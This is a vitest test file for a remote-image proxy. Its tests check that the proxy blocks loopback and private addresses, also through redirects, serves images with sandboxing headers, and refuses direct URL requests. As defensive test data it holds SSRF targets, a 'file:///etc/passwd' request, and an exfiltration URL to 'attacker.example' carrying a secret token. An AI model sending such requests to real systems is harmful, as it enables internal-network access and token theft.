import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import type { RemoteImageGrant } from "@codeden/contracts";
import { Hono } from "hono";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { publicFetch } from "../src/network/public-fetch";
import { remoteImageRoutes } from "../src/routes/remote-image";
import { errorResponse } from "../src/routes/validate";
import { ServiceError } from "../src/services/errors";
import { fetchRemoteImage } from "../src/services/remote-image";
import type { RemoteImageGrants } from "../src/services/remote-image-grants";

const PNG = Buffer.from("89504e470d0a1a0a", "hex");
let images: Server;
let port: number;

beforeAll(async () => {
  images = createServer((req, res) => {
    const routes: Record<string, () => void> = {
      "/a.png": () => res.writeHead(200, { "content-type": "image/png" }).end(PNG),
      "/page": () => res.writeHead(200, { "content-type": "text/html" }).end("<script>1</script>"),
      "/big": () => res.writeHead(200, { "content-type": "image/png" }).end(Buffer.alloc(64)),
      "/hop": () => res.writeHead(302, { location: "/a.png" }).end(),
      "/to-local": () => res.writeHead(302, { location: `http://[::1]:${port}/a.png` }).end(),
      "/missing": () => res.writeHead(404).end(),
    };
    (routes[req.url ?? ""] ?? routes["/missing"])?.();
  });
  await new Promise<void>((resolve) => images.listen(0, "127.0.0.1", resolve));
  port = (images.address() as AddressInfo).port;
});
afterAll(() => new Promise<void>((resolve) => images.close(() => resolve())));

/**
 * `https://images.test` stands for a public host, served by the local test server; every other
 * URL goes to the real `publicFetch`, which refuses this machine and private networks.
 */
const seen: string[] = [];
const scripted: typeof fetch = (input, init) => {
  const url = new URL(String(input));
  seen.push(url.href);
  if (url.host !== "images.test") return publicFetch(input, init);
  return fetch(`http://127.0.0.1:${port}${url.pathname}`, { ...init, redirect: "manual" });
};

const failure = (promise: Promise<unknown>) =>
  promise.then(
    () => null,
    (error: unknown) => (error instanceof ServiceError ? error.code : String(error)),
  );

describe("remote images (#317)", () => {
  it("never reaches this machine or a private network, by address, name or redirect", async () => {
    for (const url of [
      `http://127.0.0.1:${port}/a.png`,
      `https://localhost:${port}/a.png`,
      "https://[::1]/a.png",
      "https://192.168.1.1/a.png",
    ]) {
      expect(await failure(fetchRemoteImage(url)), url).toBe("address_blocked");
    }
    const redirected = fetchRemoteImage("https://images.test/to-local", { fetch: scripted });
    expect(await failure(redirected)).toBe("address_blocked");
  });

  it("serves the image inert: no sniffing, no script, sandboxed", async () => {
    const { app, click } = imageApp("image/svg+xml");
    const { id } = await click("https://a.example/x.svg");
    const res = await app.request(`/${id}`);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe("image/svg+xml");
    expect(res.headers.get("x-content-type-options")).toBe("nosniff");
    expect(res.headers.get("content-security-policy")).toContain("sandbox");
    expect(Buffer.from(await res.arrayBuffer())).toEqual(PNG);
    const bad = await app.request("/", json({ url: "file:///etc/passwd" }));
    expect(bad.status).toBe(400);
  });
});

describe("Load image grants (#341)", () => {
  it("refuses a direct ?url= request: only fetches the app started after a click", async () => {
    // An <img src="/api/remote-image?url=…"> that slipped into Markdown or any other HTML is
    // same-origin, so the CSP lets it through and the install cookie authorizes it.
    const { app, fetched } = imageApp();
    const leak = "https://attacker.example/p.png?d=SECRET_TOKEN";
    const res = await app.request(`/?url=${encodeURIComponent(leak)}`);
    expect(res.status).toBe(404);
    // An <img> can only GET: the click's POST needs a JSON body.
    expect((await app.request("/", { method: "POST", body: `url=${leak}` })).status).toBe(400);
    expect(fetched).toEqual([]);
  });
});

const json = (body: unknown): RequestInit => ({
  method: "POST",
  headers: { "content-type": "application/json" },
  body: JSON.stringify(body),
});

/** The image routes with a recording downloader, and the UI's click. */
function imageApp(contentType = "image/png", grants?: RemoteImageGrants) {
  const fetched: string[] = [];
  const app = new Hono()
    .onError((error, c) => errorResponse(error, c))
    .route(
      "/",
      remoteImageRoutes({
        grants,
        fetchImage: async (url) => {
          fetched.push(url);
          return { contentType, body: PNG };
        },
      }),
    );
  const click = async (url: string): Promise<RemoteImageGrant> => {
    const res = await app.request("/", json({ url }));
    expect(res.status).toBe(200);
    return (await res.json()) as RemoteImageGrant;
  };
  return { app, click, fetched };
}
